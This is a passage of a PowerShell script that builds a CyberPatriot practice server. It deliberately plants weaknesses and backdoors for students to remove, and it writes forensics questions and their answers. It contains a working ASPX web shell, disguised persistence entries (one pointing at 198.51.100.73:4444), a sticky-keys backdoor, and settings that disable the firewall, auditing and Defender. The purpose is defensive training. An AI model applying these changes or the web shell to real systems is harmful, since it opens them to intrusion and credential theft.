    Set-Reg 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList' 'dreed' 0
}
Plant 'admin-hthompson' 'hthompson (a standard user) is an administrator' { Add-ToGroup $adminsGroup 'hthompson' }
Plant 'backupop-kmiller' 'kmiller is in Backup Operators' { Add-ToGroup 'S-1-5-32-551' 'kmiller' }
Plant 'rdp-everyone' 'Everyone is in Remote Desktop Users' { Add-WellKnownToBuiltin 'S-1-5-32-555' 'S-1-1-0' }
Plant 'guest-disabled' 'Guest account enabled' {
    if ($IsDC) { Enable-ADAccount -Identity "$DomainSid-501" -ErrorAction Stop }
    else { Get-LocalUser | Where-Object { $_.SID.Value -like '*-501' } | Enable-LocalUser -ErrorAction Stop }
}
Plant 'pwneverexpires-tnguyen' "tnguyen's password never expires" {
    if ($IsDC) { if (-not (Get-ADUser tnguyen -Properties PasswordNeverExpires).PasswordNeverExpires) { throw 'flag not set' } }
    elseif (-not ([int]([ADSI]'WinNT://./tnguyen,user').Properties['UserFlags'].Value -band 0x10000)) { throw 'flag not set' }
}
Plant 'pwnotreq-gwhite' 'gwhite does not need a password' {
    if ($IsDC) { Set-ADUser gwhite -PasswordNotRequired $true -ErrorAction Stop }
    else {
        $u = [ADSI]'WinNT://./gwhite,user'
        $f = [int]$u.Properties['UserFlags'].Value
        if (-not ($f -band 0x20)) { $u.Put('UserFlags', ($f -bor 0x20)); $u.SetInfo() }
        if (-not ([int]([ADSI]'WinNT://./gwhite,user').Properties['UserFlags'].Value -band 0x20)) { throw 'flag not set' }
    }
}
$ldavisTicks = 0
Plant 'pwchanged-ldavis' 'ldavis has the password "password"' {
    if ($IsDC) { $t = (Get-ADUser ldavis -Properties PasswordLastSet).PasswordLastSet } else { $t = (Get-LocalUser ldavis).PasswordLastSet }
    if (-not $t) { throw 'no password date' }
    $Script:ldavisTicks = $t.ToUniversalTime().Ticks
}
Plant 'user-afernandez' 'new employee afernandez has no account yet' {
    if ($IsDC) { if (Get-ADUser -Filter "SamAccountName -eq 'afernandez'") { throw 'already exists' } }
    elseif (Get-LocalUser -Name 'afernandez' -ErrorAction SilentlyContinue) { throw 'already exists' }
}

Step 'Auditing'
Plant '' 'auditing off for everything' { Invoke-Exe "$env:SystemRoot\System32\auditpol.exe" @('/set', '/category:*', '/success:disable', '/failure:disable') }
$av = Get-AuditValues
if ($av['0CCE9215-69AE-11D9-BED3-505054503030'] -ne 3) { $Script:Planted.Add('audit-logon') }
if ($av['0CCE9235-69AE-11D9-BED3-505054503030'] -ne 3) { $Script:Planted.Add('audit-account') }
if (-not ($av['0CCE922B-69AE-11D9-BED3-505054503030'] -band 1)) { $Script:Planted.Add('audit-process') }

Step 'Firewall, network and services'
Plant 'fw-on' 'firewall off in every profile' { Set-NetFirewallProfile -All -Enabled False -ErrorAction Stop }
Plant 'fw-telnet' 'firewall rule allowing Telnet (TCP 23) in' {
    New-NetFirewallRule -Name 'PlantedTelnetIn' -DisplayName 'Telnet Server (TCP-In)' -Description 'Legacy inventory scanners connect over Telnet.' -Direction Inbound -Protocol TCP -LocalPort 23 -Action Allow -Profile Any -ErrorAction Stop
}
Plant 'smb1-off' 'SMBv1 on' {
    Set-SmbServerConfiguration -EnableSMB1Protocol $true -Force -ErrorAction Stop
    if (-not (Get-SmbServerConfiguration).EnableSMB1Protocol) { throw 'SMB1 feature not installed' }
}
Plant 'rdp-nla' 'Remote Desktop on, without Network Level Authentication' {
    Set-Reg 'SYSTEM\CurrentControlSet\Control\Terminal Server' 'fDenyTSConnections' 0
    Set-Reg 'SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' 'UserAuthentication' 0
}
Plant 'ra-off' 'Remote Assistance on' { Set-Reg 'SYSTEM\CurrentControlSet\Control\Remote Assistance' 'fAllowToGetHelp' 1 }
Plant 'svc-remotereg' 'Remote Registry running' { Set-Service -Name RemoteRegistry -StartupType Automatic -ErrorAction Stop; Start-Service -Name RemoteRegistry -ErrorAction SilentlyContinue }
Plant 'svc-spooler' 'Print Spooler running' { Set-Service -Name Spooler -StartupType Automatic -ErrorAction Stop; Start-Service -Name Spooler -ErrorAction SilentlyContinue }
Plant 'feat-telnet' 'Telnet Client installed' { if ("$((Get-WindowsFeature Telnet-Client).InstallState)" -ne 'Installed') { throw 'not installed' } }
Plant 'feat-ps2' 'PowerShell 2.0 engine installed' { if ("$((Get-WindowsFeature PowerShell-V2).InstallState)" -ne 'Installed') { throw 'not installed' } }
Plant 'upd-auto' 'automatic updates turned off by policy' { Set-Reg 'SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU' 'NoAutoUpdate' 1 }
Plant 'upd-svc' 'Windows Update service disabled' { Stop-Service -Name wuauserv -Force -ErrorAction SilentlyContinue; Set-Service -Name wuauserv -StartupType Disabled -ErrorAction Stop }

Step 'Backdoors'
Plant 'bd-service' 'service WinUpdateHelper' {
    New-Dummy 'C:\ProgramData\WinUpdate\svchost.exe'
    New-Service -Name 'WinUpdateHelper' -DisplayName 'Windows Update Helper' -Description 'Keeps Windows Update components healthy.' -BinaryPathName '"C:\ProgramData\WinUpdate\svchost.exe" -k netsvcs' -StartupType Manual -ErrorAction Stop | Out-Null
}
Plant 'bd-task' 'scheduled task AdobeAcrobatSync' {
    New-Dummy "$Libraries\AcroSync.exe"
    $a = New-ScheduledTaskAction -Execute "$Libraries\AcroSync.exe" -Argument '--sync 198.51.100.73:4444'
    Register-ScheduledTask -TaskName 'AdobeAcrobatSync' -TaskPath '\' -Action $a -Trigger (New-ScheduledTaskTrigger -AtLogOn) -User 'SYSTEM' -RunLevel Highest -Description 'Adobe Acrobat document sync.' -Force -ErrorAction Stop
}
Plant 'bd-runkey' 'Run key OneDriveSetup' {
    New-Dummy "$Libraries\OneDriveSetup.exe"
    Set-Reg 'SOFTWARE\Microsoft\Windows\CurrentVersion\Run' 'OneDriveSetup' "`"$Libraries\OneDriveSetup.exe`" /silent" 'String'
}
Plant 'bd-startup' 'script in the all-users Startup folder' {
    $vbs = 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\WindowsHelper.vbs'
    Set-Content -LiteralPath $vbs -Value ('CreateObject("WScript.Shell").Run """' + $Libraries + '\OneDriveSetup.exe"" /silent", 0') -Encoding ASCII
}
if ($DefenderOff) {
    Plant 'bd-sethc' 'sticky keys backdoor' { Set-Reg 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe' 'Debugger' 'C:\Windows\System32\cmd.exe' 'String' }
} else { Write-Host '  [skipped] sticky keys backdoor: Defender is still on and would remove it' -ForegroundColor Yellow }
Plant 'bd-netcat' 'netcat in C:\Windows' { New-Dummy 'C:\Windows\nc.exe' }
Plant 'bd-cmdautorun' 'cmd.exe AutoRun command' { Set-Reg 'SOFTWARE\Microsoft\Command Processor' 'AutoRun' "`"$Libraries\OneDriveSetup.exe`" /silent" 'String' }

Step 'Prohibited software and files'
Plant 'sw-wireshark' 'Wireshark' { New-FakeProgram -Key 'Wireshark' -DisplayName 'Wireshark 4.2.5 64-bit' -Version '4.2.5' -Publisher 'The Wireshark developer community, https://www.wireshark.org' -Dir 'C:\Program Files\Wireshark' -Exe 'Wireshark.exe' -StartMenu 'Wireshark.lnk' }
Plant 'sw-angryip' 'Angry IP Scanner' { New-FakeProgram -Key 'Angry IP Scanner' -DisplayName 'Angry IP Scanner' -Version '3.9.1' -Publisher 'Angry IP Scanner' -Dir 'C:\Program Files\Angry IP Scanner' -Exe 'ipscan.exe' -StartMenu 'Angry IP Scanner.lnk' }
Plant 'sw-pinball' 'Space Cadet Pinball' { New-FakeProgram -Key 'SpaceCadetPinball' -DisplayName '3D Pinball for Windows - Space Cadet' -Version '5.1.2600' -Publisher 'Maxis' -Dir 'C:\Program Files (x86)\Space Cadet Pinball' -Exe 'PINBALL.EXE' -StartMenu 'Games\Space Cadet Pinball.lnk' }
Plant 'sw-john' 'John the Ripper (portable)' {
    New-Dummy 'C:\Tools\john-1.9.0-jumbo\run\john.exe'
    Set-Content -LiteralPath 'C:\Tools\john-1.9.0-jumbo\run\password.lst' -Value '123456', 'password', 'letmein', 'qwerty', 'dragon', 'monkey'
    Set-Content -LiteralPath 'C:\Tools\john-1.9.0-jumbo\README.txt' -Value 'John the Ripper 1.9.0-jumbo-1 (Windows build)'
}
$mp3 = [byte[]](0x49, 0x44, 0x33, 3, 0, 0, 0, 0, 0, 0)
$mp4 = [byte[]](0, 0, 0, 0x18, 0x66, 0x74, 0x79, 0x70, 0x69, 0x73, 0x6F, 0x6D)
Plant 'file-mp3' 'MP3 files' {
    New-FakeMedia 'C:\Users\Public\Music\summer_mix.mp3' $mp3
    New-FakeMedia 'C:\Users\Public\Music\Ringtones\track07.mp3' $mp3
    New-FakeMedia 'C:\Shares\Public\.archive\road_trip.mp3' $mp3
    (Get-Item -LiteralPath 'C:\Shares\Public\.archive' -Force).Attributes = 'Directory, Hidden'
}
Plant 'file-video' 'video file' { New-FakeMedia 'C:\Users\Public\Videos\Captures\movie_night.mp4' $mp4 }
Plant 'file-passwords' 'plaintext password file' {
    [void][IO.Directory]::CreateDirectory('C:\Users\Public\Documents\IT')
    Set-Content -LiteralPath 'C:\Users\Public\Documents\IT\passwords.txt' -Value 'Server logins (do not share)', 'Administrator : Winter2025!', 'svc_backup : Backup#2024', 'payroll portal : CobaltPay99'
    Set-Content -LiteralPath 'C:\Users\Public\Documents\IT\printer_setup.txt' -Value 'Print server retired in March. Use the copier on floor 2.'
}
Plant 'edge-smartscreen' 'Edge SmartScreen turned off by policy' { Set-Reg 'SOFTWARE\Policies\Microsoft\Edge' 'SmartScreenEnabled' 0 }

Step 'File shares'
$everyoneName = Get-SidName 'S-1-1-0'
Plant 'share-public' 'Public share with Everyone full control' {
    [void][IO.Directory]::CreateDirectory('C:\Shares\Public\Handbook')
    Set-Content -LiteralPath 'C:\Shares\Public\Handbook\Employee_Handbook.txt' -Value "$Company employee handbook", 'Section 1: Working hours are 8:00 to 4:30.', 'Section 2: Report lost badges to IT.'
    New-SmbShare -Name 'Public' -Path 'C:\Shares\Public' -FullAccess $everyoneName -Description 'Company handbook and forms' -ErrorAction Stop | Out-Null
}
Plant 'share-payroll' 'hidden share Payroll$' {
    [void][IO.Directory]::CreateDirectory('C:\Shares\Payroll')
    Set-Content -LiteralPath 'C:\Shares\Payroll\payroll_2026_q3.csv' -Value 'employee,salary', 'rmorgan,81000', 'jlee,76500', 'tnguyen,52000'
    New-SmbShare -Name 'Payroll$' -Path 'C:\Shares\Payroll' -FullAccess $everyoneName -ErrorAction Stop | Out-Null
    & icacls.exe 'C:\Shares\Payroll' /grant '*S-1-1-0:(OI)(CI)M' | Out-Null
}

Step 'Other system settings'
Plant 'reg-autoplay' 'AutoPlay on for every drive' { Set-Reg 'SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer' 'NoDriveTypeAutoRun' 0 }
Plant 'reg-wdigest' 'WDigest keeps passwords in memory' { Set-Reg 'SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential' 1 }
Plant 'reg-installelevated' 'Windows Installer always installs elevated' { Set-Reg 'SOFTWARE\Policies\Microsoft\Windows\Installer' 'AlwaysInstallElevated' 1 }
Plant 'reg-lsappl' 'LSA protection off' { Set-Reg $Lsa 'RunAsPPL' 0 }
Plant 'reg-inactivity' 'no screen lock after inactivity' { Remove-RegValue $Sys 'InactivityTimeoutSecs' }

if ($IsDC) {
    Step 'Active Directory, DNS and Group Policy'
    Plant 'ad-schemaadmins' 'mchen is in Schema Admins' { Add-ADGroupMember -Identity "$DomainSid-518" -Members 'mchen' -ErrorAction Stop }
    Plant 'ad-asrep' 'svc_sql does not need Kerberos pre-authentication' { Set-ADAccountControl -Identity 'svc_sql' -DoesNotRequirePreAuth $true -ErrorAction Stop }
    Plant 'ad-reversible-user' "bwalker's password is stored with reversible encryption" { Set-ADUser -Identity 'bwalker' -AllowReversiblePasswordEncryption $true -ErrorAction Stop }
    Plant 'ad-delegation' 'svc_web is trusted for unconstrained delegation' {
        Set-ADUser -Identity 'svc_web' -ServicePrincipalNames @{ Add = "HTTP/intranet.$Domain" } -ErrorAction Stop
        Set-ADAccountControl -Identity 'svc_web' -TrustedForDelegation $true -ErrorAction Stop
    }
    Plant 'ad-maq' 'any user can add 10 computers to the domain' { Set-ADObject -Identity $Script:DomainDN -Replace @{ 'ms-DS-MachineAccountQuota' = 10 } -ErrorAction Stop }
    Plant 'ad-prewin2k' 'Anonymous Logon and Everyone in Pre-Windows 2000 Compatible Access' {
        Add-WellKnownToBuiltin 'S-1-5-32-554' 'S-1-5-7'
        Add-WellKnownToBuiltin 'S-1-5-32-554' 'S-1-1-0'
    }
    Plant 'dns-xfer' 'DNS zone transfers to any server' { Set-DnsServerPrimaryZone -Name $Domain -SecureSecondaries TransferAnyServer -ErrorAction Stop }
    Plant 'dns-dynupdate' 'DNS accepts insecure dynamic updates' { Set-DnsServerPrimaryZone -Name $Domain -DynamicUpdate NonsecureAndSecure -ErrorAction Stop }
    $RogueGpo = ''
    Plant 'gpo-rogue' 'Group Policy "Workstation Updates" turns Defender real-time protection off' {
        $g = New-GPO -Name 'Workstation Updates' -Comment 'Update helper settings for all computers.' -ErrorAction Stop
        Set-GPRegistryValue -Guid $g.Id -Key 'HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection' -ValueName 'DisableRealtimeMonitoring' -Type DWord -Value 1 -ErrorAction Stop | Out-Null
        New-GPLink -Guid $g.Id -Target $Script:DomainDN -LinkEnabled Yes -ErrorAction Stop | Out-Null
        $Script:RogueGpo = $g.Id.ToString()
    }
    & gpupdate.exe /target:computer /force 2>&1 | Out-Null
    Start-Sleep -Seconds 5
    if (-not (Get-MpComputerStatus).RealTimeProtectionEnabled) { $Script:Planted.Add('def-realtime') }
    if ("$(Get-Reg 'SYSTEM\CurrentControlSet\Services\NTDS\Parameters' 'LDAPServerIntegrity')" -eq '1' -and -not $Script:Planted.Contains('ad-ldapsign')) { $Script:Planted.Add('ad-ldapsign') }
}
if ($HasWeb) {
    Step 'Website and FTP site'
    $appcmd = "$env:SystemRoot\System32\inetsrv\appcmd.exe"
    Plant '' 'company website' {
        if (-not (Test-Path -LiteralPath $appcmd)) { throw 'IIS is not installed' }
        [void][IO.Directory]::CreateDirectory('C:\inetpub\wwwroot\uploads')
        Set-Content -LiteralPath 'C:\inetpub\wwwroot\index.html' -Value "<!DOCTYPE html><html><head><title>$Company</title></head><body><h1>$Company</h1><p>Freight scheduling and vendor portal. Vendors upload invoices to our FTP site.</p></body></html>"
        Set-Content -LiteralPath 'C:\inetpub\wwwroot\uploads\README.txt' -Value 'Vendor photo uploads.'
        Set-Service -Name W3SVC -StartupType Automatic -ErrorAction Stop
        Start-Service -Name W3SVC -ErrorAction SilentlyContinue
    }
    Plant 'iis-dirbrowse' 'directory browsing on' { Invoke-Exe $appcmd @('set', 'config', 'Default Web Site', '/section:system.webServer/directoryBrowse', '/enabled:true') }
    if ($DefenderOff) {
        Plant 'web-shell' 'web shell in the uploads folder' {
            Set-Content -LiteralPath 'C:\inetpub\wwwroot\uploads\img_upload.aspx' -Value '<%@ Page Language="C#" %><% if (Request["c"] != null) { var p = new System.Diagnostics.Process(); p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c " + Request["c"]; p.StartInfo.UseShellExecute = false; p.StartInfo.RedirectStandardOutput = true; p.Start(); Response.Write("<pre>" + Server.HtmlEncode(p.StandardOutput.ReadToEnd()) + "</pre>"); } %>'
        }
    } else { Write-Host '  [skipped] web shell: Defender is still on and would remove it' -ForegroundColor Yellow }
    Plant 'web-bak' 'web.config.bak with the database password' {
        Set-Content -LiteralPath 'C:\inetpub\wwwroot\web.config.bak' -Value '<?xml version="1.0"?>', '<configuration>', '  <connectionStrings>', '    <add name="Freight" connectionString="Server=db01;Database=freight;User Id=sa;Password=Fr3ight!Sa2023;" />', '  </connectionStrings>', '</configuration>'
    }
    Plant 'iis-poweredby' 'IIS sends X-Powered-By' {
        $x = [xml](Get-Content -LiteralPath "$env:SystemRoot\System32\inetsrv\config\applicationHost.config" -Raw)
        if (-not $x.SelectSingleNode("//customHeaders/add[@name='X-Powered-By']")) { Invoke-Exe $appcmd @('set', 'config', '/section:system.webServer/httpProtocol', "/+customHeaders.[name='X-Powered-By',value='ASP.NET']", '/commit:apphost') }
    }
    Plant 'iis-gamesite' 'website Arcade on port 8080' {
        [void][IO.Directory]::CreateDirectory('C:\inetpub\arcade')
        Set-Content -LiteralPath 'C:\inetpub\arcade\index.html' -Value '<html><body><h1>Lunch Break Arcade</h1><p>Flash games mirror.</p></body></html>'
        Invoke-Exe $appcmd @('add', 'site', '/name:Arcade', '/bindings:http/*:8080:', '/physicalPath:C:\inetpub\arcade')
    }
    Plant 'ftp-anon' 'FTP site Vendors allows anonymous logins' {
        [void][IO.Directory]::CreateDirectory('C:\inetpub\ftproot\invoices')
        Set-Content -LiteralPath 'C:\inetpub\ftproot\invoices\INV-20441.txt' -Value 'Invoice INV-20441, Granite Freight, 12 pallets.'
        Invoke-Exe $appcmd @('add', 'site', '/name:Vendors', '/bindings:ftp/*:21:', '/physicalPath:C:\inetpub\ftproot')
        Invoke-Exe $appcmd @('set', 'site', 'Vendors', '/ftpServer.security.authentication.anonymousAuthentication.enabled:true', '/ftpServer.security.authentication.basicAuthentication.enabled:true', '/ftpServer.security.ssl.controlChannelPolicy:SslAllow', '/ftpServer.security.ssl.dataChannelPolicy:SslAllow')
        Invoke-Exe $appcmd @('set', 'config', 'Vendors', '/section:system.ftpServer/security/authorization', "/+[accessType='Allow',users='*',permissions='Read,Write']", '/commit:apphost')
        Set-Service -Name FTPSVC -StartupType Automatic -ErrorAction Stop
        Restart-Service -Name FTPSVC -ErrorAction SilentlyContinue
    }
}

# --- Forensics questions ----------------------------------------------------------------

Step 'Forensics questions'
$salt = [guid]::NewGuid().ToString('N')
$Forensics = New-Object System.Collections.Generic.List[object]
$desk = 'C:\Users\Public\Desktop'
[void][IO.Directory]::CreateDirectory($desk)
function Add-Question {
    param([string]$Question, [string]$Examples, [string[]]$Answers)
    $n = $Forensics.Count + 1
    $file = Join-Path $desk "Forensics Question $n.txt"
    $text = @("Forensics Question $n", '', $Question, '', 'EXAMPLES:', $Examples, '', 'ANSWER: <Type Answer Here>')
    Set-Content -LiteralPath $file -Value $text
    # The Public Desktop is admin-only; once UAC is back on, Notepad could not save the answer.
    & icacls.exe $file /grant '*S-1-5-11:M' | Out-Null
    $Forensics.Add([ordered]@{ N = $n; File = $file; Hashes = @($Answers | ForEach-Object { Get-AnswerHash $salt $_ }) })
    Write-Host "  [ok]      Forensics Question $n" -ForegroundColor Green
}
try {
    Set-Content -LiteralPath 'C:\Users\Public\Documents\memo.txt' -Value 'Quarterly operations meeting moved to Thursday at 10:00.'
    Set-Content -LiteralPath 'C:\Users\Public\Documents\memo.txt' -Stream 'secret' -Value 'Reminder: the code word for the server room is MARIGOLD.'
    Add-Question 'The file C:\Users\Public\Documents\memo.txt hides a second message somewhere other than its normal contents. What is the code word in it?' 'SUNFLOWER' 'MARIGOLD'
} catch { Write-Host "  [skipped] question about the hidden stream: $($_.Exception.Message)" -ForegroundColor Yellow }
try {
    [void][IO.Directory]::CreateDirectory('C:\Shares\Public\Handbook')
    Set-Content -LiteralPath 'C:\Shares\Public\Handbook\note.txt' -Value 'Found taped under the front desk keyboard:', 'VGhlIHZhdWx0IGNvZGUgaXMgNzM0MQ=='
    Add-Question 'A note in the Public share (Handbook\note.txt) holds an encoded message. Decode it. What is the vault code?' '1234' '7341'
} catch { }
if ($Script:Planted.Contains('bd-task')) { Add-Question 'A scheduled task added by an attacker tries to reach a remote computer when anyone signs in. What IP address does it connect to?' '203.0.113.5' '198.51.100.73' }
if ($IsDC -and $Script:Planted.Contains('gpo-rogue')) { Add-Question 'One Group Policy object in this domain turns off Microsoft Defender real-time protection. What is the name of that GPO?' 'Default Domain Policy' 'Workstation Updates' }
if ($HasWeb -and $Script:Planted.Contains('sw-john')) {
    $h = (Get-FileHash -LiteralPath 'C:\Tools\john-1.9.0-jumbo\run\john.exe' -Algorithm SHA256).Hash
    Add-Question 'A password cracker was left on this server. What is the SHA-256 hash of its main program, C:\Tools\john-1.9.0-jumbo\run\john.exe?' '9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08' $h
}
if ($Role -eq 'Combined') {
    if ($Script:Planted.Contains('web-shell')) {
        try {
            Invoke-Exe "$env:SystemRoot\System32\icacls.exe" @('C:\inetpub\wwwroot\uploads\img_upload.aspx', '/setowner', "$NetBios\dreed")
            Add-Question 'Which user account owns the web shell file that was uploaded to the website (C:\inetpub\wwwroot\uploads\img_upload.aspx)? Give the username only.' 'jsmith' @('dreed', "$NetBios\dreed")
        } catch { Write-Host "  [skipped] question about the web shell owner: $($_.Exception.Message)" -ForegroundColor Yellow }
    }
    try {
        $hist = 'C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine'
        [void][IO.Directory]::CreateDirectory($hist)
        Add-Content -LiteralPath (Join-Path $hist 'ConsoleHost_history.txt') -Value 'Get-ADUser -Filter *', 'cd C:\Tools', 'Invoke-WebRequest -Uri http://files.cobalt-mirror.example/tools/john-1.9.0-jumbo-win64.zip -OutFile C:\Tools\john.zip', 'Expand-Archive C:\Tools\john.zip C:\Tools', 'Remove-Item C:\Tools\john.zip'
        Add-Question 'Someone downloaded a password cracker to this server with PowerShell. What is the full URL it was downloaded from?' 'http://example.com/files/tool.zip' @('http://files.cobalt-mirror.example/tools/john-1.9.0-jumbo-win64.zip', 'files.cobalt-mirror.example/tools/john-1.9.0-jumbo-win64.zip')
    } catch { Write-Host "  [skipped] question about the PowerShell history: $($_.Exception.Message)" -ForegroundColor Yellow }
    try {
        [void][IO.Directory]::CreateDirectory('C:\inetpub\ftproot\invoices')
        Set-Content -LiteralPath 'C:\inetpub\ftproot\invoices\INV-20447.txt' -Value 'Vendor note (scrambled so nobody can read it):', 'GUR ONPXHC NPPBHAG CNFFJBEQ VF TENAVGR42'
        Add-Question 'A vendor left a scrambled note on the FTP site (invoices\INV-20447.txt). Unscramble it. What password does it give?' 'HUNTER7' 'GRANITE42'
    } catch { }
}

# --- README -----------------------------------------------------------------------------

Step 'README'
$authorized = @($People | Where-Object { $_.Kind -ne 'Unauthorized' } | ForEach-Object { $_.Name })
if ($IsDC) { $authorized += @($ServiceAccounts | ForEach-Object { $_.Name }) }
$adminBlock = (@($People | Where-Object { $_.Kind -eq 'Admin' }) | ForEach-Object {
        $label = $_.Name
        if ($_.Name -eq $MainUser) { $label += ' (you)' }
        "$label`n`tpassword: $($_.Pw)"
    }) -join "`n"
$userList = @($People | Where-Object { $_.Kind -eq 'User' })
if ($IsDC) { $userList += $ServiceAccounts }
$userBlock = @($userList | ForEach-Object { $_.Name }) -join "`n"
if ($Role -eq 'Combined') {
    $imageName = 'Windows Server 2022 - Domain Controller and Web Server'
    $scenario = "This server is the domain controller for <b>$Domain</b> (Active Directory and DNS for the whole company), and it also hosts the public website of $Company (IIS, <b>Default Web Site</b>) and the <b>Vendors</b> FTP site, where freight vendors upload invoices with their own accounts. Anonymous FTP must not be allowed. The previous IT contractor (Dana Reed) left suddenly, and the security team believes she left ways back in. Administrators manage the server over Remote Desktop. The <b>Public</b> share holds the employee handbook and must stay available to employees (read only)."
    $critical = '<li>Active Directory Domain Services and DNS (cobaltridge.local)</li><li>IIS website <b>Default Web Site</b> (index.html must stay)</li><li>IIS FTP site <b>Vendors</b> (vendors sign in with their own accounts; no anonymous access)</li><li>Remote Desktop for administrators</li><li>SMB file share <b>Public</b> (employees read it; nobody but administrators changes it)</li><li>Service accounts <b>svc_sql</b> and <b>svc_web</b> are used by the database and intranet servers. Keep them.</li>'
} elseif ($IsDC) {
    $imageName = 'Windows Server 2022 - Domain Controller'
    $scenario = "$Company has just promoted this server to be the domain controller for <b>$Domain</b>. It runs Active Directory and DNS for the whole company, so both must keep working. The previous IT contractor (Dana Reed) left suddenly, and the security team believes she left ways back in. Administrators manage the server over Remote Desktop. Company file shares are on this server: the <b>Public</b> share holds the handbook and must stay available to employees (read only)."
    $critical = '<li>Active Directory Domain Services and DNS (cobaltridge.local)</li><li>Remote Desktop for administrators</li><li>SMB file share <b>Public</b> (employees read it; nobody but administrators changes it)</li><li>Service accounts <b>svc_sql</b> and <b>svc_web</b> are used by the database and intranet servers. Keep them.</li>'
} else {
    $imageName = 'Windows Server 2022 - Web/File Server'
    $scenario = "This server hosts the public website of $Company (IIS, <b>Default Web Site</b>) and the <b>Vendors</b> FTP site, where freight vendors upload invoices with their own accounts. Anonymous FTP must not be allowed. The previous IT contractor (Dana Reed) left suddenly, and the security team believes she left ways back in. Administrators manage the server over Remote Desktop. The <b>Public</b> share holds the employee handbook and must stay available to employees (read only)."
    $critical = '<li>IIS website <b>Default Web Site</b> (index.html must stay)</li><li>IIS FTP site <b>Vendors</b> (vendors sign in with their own accounts; no anonymous access)</li><li>Remote Desktop for administrators</li><li>SMB file share <b>Public</b> (employees read it; nobody but administrators changes it)</li>'
}
$readme = @'
<!DOCTYPE html><html><head><meta charset="utf-8"><title>CyberPatriot README</title>
<style>body{font-family:Segoe UI,Arial,sans-serif;max-width:900px;margin:24px auto;padding:0 18px;color:#111;line-height:1.45}h1{color:#0b2a4a}h2{color:#0b2a4a;border-bottom:1px solid #ccd;padding-bottom:3px}pre{background:#f4f5f7;border:1px solid #dde;padding:10px 14px;font-size:15px}.note{background:#fff7e0;border:1px solid #f0d48a;padding:8px 12px}</style></head><body>
<h1>CyberPatriot Practice Image: {{IMAGE}}</h1>
<p class="note">This is a practice image. The Scoring Report on the desktop updates every minute.</p>
<h2>Forensics Questions</h2>
<p>Answer the Forensics Questions on the desktop before you change anything that could destroy the evidence. Type each answer after <b>ANSWER:</b> and save the file.</p>
<h2>Competition Scenario</h2>
<p>{{SCENARIO}}</p>
<p>Company security policies:</p>
<ul>
<li>Only the users listed below may have accounts on this server, and only the listed administrators may be administrators.</li>
<li>Every account must have a secure password. Passwords must expire and must be at least 10 characters long.</li>
<li>Hacking tools, password crackers, network scanners, games and personal media files are not allowed on company servers.</li>
<li>Payroll data must never be shared over the network.</li>
<li>This server does not print.</li>
<li>Keep the latest stable versions of Windows and installed programs where you can, without breaking the critical services.</li>
</ul>
<p>A new employee, <b>Ana Fernandez</b>, starts Monday. Create a standard (non-administrator) account for her with the username <b>afernandez</b>.</p>
<h2>Authorized Administrators and Users</h2>
<pre>Authorized Administrators:
{{ADMINS}}

Authorized Users:
{{USERS}}</pre>
<h2>Critical Services</h2>
<ul>{{CRITICAL}}</ul>
<h2>Competition Guidelines</h2>
<ul><li>Do not remove the CyberPatriot folder (C:\CyberPatriot) or the scoring task; that ends scoring.</li><li>Points are taken away for breaking critical services or removing authorized users.</li></ul>
</body></html>
'@
$readme = $readme.Replace('{{IMAGE}}', $imageName).Replace('{{SCENARIO}}', $scenario).Replace('{{ADMINS}}', $adminBlock).Replace('{{USERS}}', $userBlock).Replace('{{CRITICAL}}', $critical)
[IO.File]::WriteAllText((Join-Path $Root 'README.html'), $readme, (New-Object System.Text.UTF8Encoding($false)))
New-Shortcut (Join-Path $desk 'CyberPatriot README.lnk') (Join-Path $Root 'README.html')
New-Shortcut (Join-Path $desk 'Scoring Report.lnk') (Join-Path $Root 'ScoringReport.html')

# --- Scoring engine ---------------------------------------------------------------------

Step 'Scoring engine'
Copy-Item -LiteralPath $scoringSource -Destination (Join-Path $Root 'scoring.ps1') -Force
# Built key by key: as one [ordered]@{ } literal this crashed on a real build ("Argument types do not match").
$config = New-Object System.Collections.Specialized.OrderedDictionary
$config['Role'] = $Role
$config['ImageName'] = $imageName
$config['Domain'] = $Domain
$config['DomainDN'] = $Script:DomainDN
$config['DomainSid'] = $DomainSid
$config['MainUser'] = $MainUser
$config['AuthorizedUsers'] = @($authorized)
$config['Planted'] = @($Script:Planted)
$config['Forensics'] = @($Forensics)
$config['Salt'] = $salt
$config['LdavisPwdTicks'] = [string]$Script:ldavisTicks
$config['RogueGpo'] = [string]$Script:RogueGpo
$config['SetupTime'] = (Get-Date).ToUniversalTime().ToString('o')
$cfgFile = Join-Path $Root 'config.json'
$config | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $cfgFile -Encoding UTF8

# Issues that need the toolkit's other tools (updates, reports, forensics); extras.ps1 adds them to config.json.
$extras = Join-Path $PSScriptRoot 'extras.ps1'
if (-not (Test-Path -LiteralPath $extras)) { $extras = Join-Path $PSScriptRoot 'vm\extras.ps1' }
if (Test-Path -LiteralPath $extras) {
    Step 'Extra issues for updates.ps1, reports.ps1 and forensics.ps1'
    & powershell.exe -NoProfile -ExecutionPolicy Bypass -File $extras -FromSetup
}

# Baseline: anything already "fixed" (or not checkable here) right after planting is dropped,
# so the image starts at zero and every point is earned.
$base = Join-Path $Root 'baseline.json'
& powershell.exe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $Root 'scoring.ps1') -Json $base -Quiet
if (Test-Path -LiteralPath $base) {
    $b = Get-Content -LiteralPath $base -Raw | ConvertFrom-Json
    $drop = @($b.Found) + @(@($b.Errors) | ForEach-Object { ($_ -split ':')[0] })
    foreach ($p in @($b.Penalties)) { Write-Host "  [warning] penalty at the start: $p" -ForegroundColor Yellow }
    # Re-read config.json: extras.ps1 added issues and questions to it.
    $cur = Get-Content -LiteralPath $cfgFile -Raw | ConvertFrom-Json
    $Script:Planted = New-Object System.Collections.Generic.List[string]
    foreach ($id in @($cur.Planted)) {
